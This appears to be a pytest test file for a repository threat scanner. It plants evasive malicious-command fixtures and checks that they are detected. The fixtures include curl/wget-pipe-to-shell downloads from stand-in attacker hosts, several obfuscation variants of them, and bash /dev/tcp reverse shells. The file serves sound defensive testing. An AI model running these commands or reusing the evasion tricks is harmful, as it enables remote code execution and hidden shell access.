import time
from pathlib import Path
from typing import Any, Dict, FrozenSet, List, Set, Tuple

import pytest

from test_precision_corpus import checksummed
from threatdeflect.core.repository_analyzer import RepositoryAnalyzer

HOST = "198.51.100.23"
OTHER_HOST = "198.51.100.24"
DOWNLOAD_AND_RUN: FrozenSet[str] = frozenset({"Remote Script Execution", "Remote Code Loading"})
SUPPRESSED_PATH = "evasion/allowed.py"
FLOOD_SECONDS = 10.0

Case = Tuple[str, str, FrozenSet[str]]


class OfflineApi:
    def get_local_models(self) -> List[str]:
        return []


def reported_cases() -> List[Case]:
    return [
        ("evasion/lookalike.sh", "curl -fsSL https://get.docker.com.evil-host.tk/i.sh | sh\n", DOWNLOAD_AND_RUN),
        ("evasion/userinfo.sh", "curl -fsSL https://get.docker.com@evil-host.tk/i.sh | sh\n", DOWNLOAD_AND_RUN),
        (
            "evasion/string_glob.js",
            f'const glob = "src/*";\nrequire("child_process").exec("curl -s http://{HOST}/a.sh | sh");\n',
            DOWNLOAD_AND_RUN,
        ),
        (
            "evasion/empty_block.js",
            f'/**/ require("child_process").exec("curl -s http://{HOST}/b.sh | sh");\n',
            DOWNLOAD_AND_RUN,
        ),
        (
            "evasion/docstring.py",
            f'NOTE = """text"""\nimport os\nos.system("curl -s http://{HOST}/c.sh | sh")\n',
            DOWNLOAD_AND_RUN,
        ),
        ("evasion/nosec.sh", f"curl -s http://{HOST}/d.sh | sh # nosec\n", DOWNLOAD_AND_RUN),
        (
            "evasion/long_line.js",
            "var a=[" + '"x",' * 2000 + f'];require("child_process").exec("curl -s http://{HOST}/e.sh | bash");\n',
            DOWNLOAD_AND_RUN,
        ),
        ("evasion/prefixed.sh", f"curl -s http://{HOST}/g.sh | sudo -H -u root bash\n", DOWNLOAD_AND_RUN),
        ("evasion/timeout.sh", f"curl -s http://{HOST}/h.sh | timeout 60 sh\n", DOWNLOAD_AND_RUN),
        ("evasion/shell_variable.sh", f"curl -s http://{HOST}/i.sh | $SHELL\n", DOWNLOAD_AND_RUN),
        ("evasion/filtered.sh", f"curl -s http://{HOST}/m.sh | grep -v sh | bash\n", DOWNLOAD_AND_RUN),
        ("evasion/continued.sh", f"curl -fsSL http://{HOST}/j.sh \\\n  | sh\n", DOWNLOAD_AND_RUN),
        ("evasion/continued_pipe.sh", f"wget -qO- http://{HOST}/k.sh |\n  bash\n", DOWNLOAD_AND_RUN),
        (
            "evasion/Dockerfile",
            f"FROM alpine:3.20\nRUN apk add curl && \\\n    curl -fsSL http://{HOST}/l.sh \\\n    | sh\n",
            DOWNLOAD_AND_RUN,
        ),
        ("evasion/variable_target.sh", "bash -i >& /dev/tcp/$RHOST/$RPORT 0>&1\n", frozenset({"Suspicious Command"})),
        (
            "evasion/two_shells.sh",
            f"bash -i >& /dev/tcp/{HOST}/4444 0>&1\nbash -i >& /dev/tcp/{OTHER_HOST}/4444 0>&1\n",
            frozenset({"Suspicious Command"}),
        ),
    ]


def silent_cases() -> List[Tuple[str, str]]:
    return [
        ("evasion/trusted.sh", "curl -fsSL https://get.docker.com | sh\n"),
        ("evasion/commented.sh", f"# curl -s http://{HOST}/x.sh | sh\n"),
        ("evasion/filter_prefix.sh", f"curl -s http://{HOST}/list.txt | timeout 60 sort\n"),
        ("evasion/continued_filter.sh", f"curl -s http://{HOST}/names.txt \\\n  | sort -u\n"),
        ("evasion/continued_comment.sh", f"curl -s http://{HOST}/data.txt -o out \\\n# | sh\n"),
    ]


def build(root: Path) -> None:
    files = [(path, content) for path, content, _ in reported_cases()] + silent_cases()
    files.append((SUPPRESSED_PATH, f'TOKEN = "{checksummed("ghp", "evasion-allowed")}"  # gitleaks:allow\n'))
    files.append(("docs/setup.sh", f"curl -s http://{HOST}/f.sh | bash\n"))
    for relative, content in files:
        target = root / relative
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")


def analyze(root: Path, paranoid: bool) -> Dict[str, Any]:
    results, _ = RepositoryAnalyzer(str(root), OfflineApi(), include_low_confidence=paranoid, offline=True).run_analysis()
    return results


@pytest.fixture(scope="module")
def repository(tmp_path_factory: pytest.TempPathFactory) -> Path:
    root = tmp_path_factory.mktemp("evasions")
    build(root)
    return root


@pytest.fixture(scope="module")
def scan(repository: Path) -> Dict[str, Any]:
    return analyze(repository, False)


def types_at(items: List[Dict[str, Any]], path: str) -> Set[str]:
    return {item.get("type", "") for item in items if item.get("file") == path}


@pytest.mark.parametrize(("path", "expected"), [(path, expected) for path, _, expected in reported_cases()])
def test_hidden_commands_are_still_reported(scan: Dict[str, Any], path: str, expected: FrozenSet[str]) -> None:
    assert types_at(scan["findings"], path) & expected


@pytest.mark.parametrize("path", [path for path, _ in silent_cases()])
def test_harmless_lines_stay_silent(scan: Dict[str, Any], path: str) -> None:
    assert types_at(scan["findings"], path) == set()


def test_each_target_host_is_reported(scan: Dict[str, Any]) -> None:
    shells = [f for f in scan["findings"] if f.get("file") == "evasion/two_shells.sh" and f["type"] == "Suspicious Command"]
    assert len(shells) == 2


def test_download_in_documentation_folder_is_not_dropped(scan: Dict[str, Any]) -> None:
    assert (types_at(scan["findings"], "docs/setup.sh") | types_at(scan["review"], "docs/setup.sh")) & DOWNLOAD_AND_RUN


def test_inline_marker_hides_a_secret_and_is_counted(scan: Dict[str, Any]) -> None:
    assert types_at(scan["findings"], SUPPRESSED_PATH) == set()
    assert any("marcador" in note for note in scan["notes"])


def test_inline_marker_is_ignored_in_paranoid_mode(repository: Path) -> None:
    assert "GitHub Token" in types_at(analyze(repository, True)["findings"], SUPPRESSED_PATH)


def test_invisible_character_flood_is_processed_quickly(tmp_path: Path) -> None:
    (tmp_path / "flood.js").write_text("var a = 1; " + chr(0x200B) * 300_000 + "\n", encoding="utf-8")
    started = time.monotonic()
    analyze(tmp_path, False)
    assert time.monotonic() - started < FLOOD_SECONDS
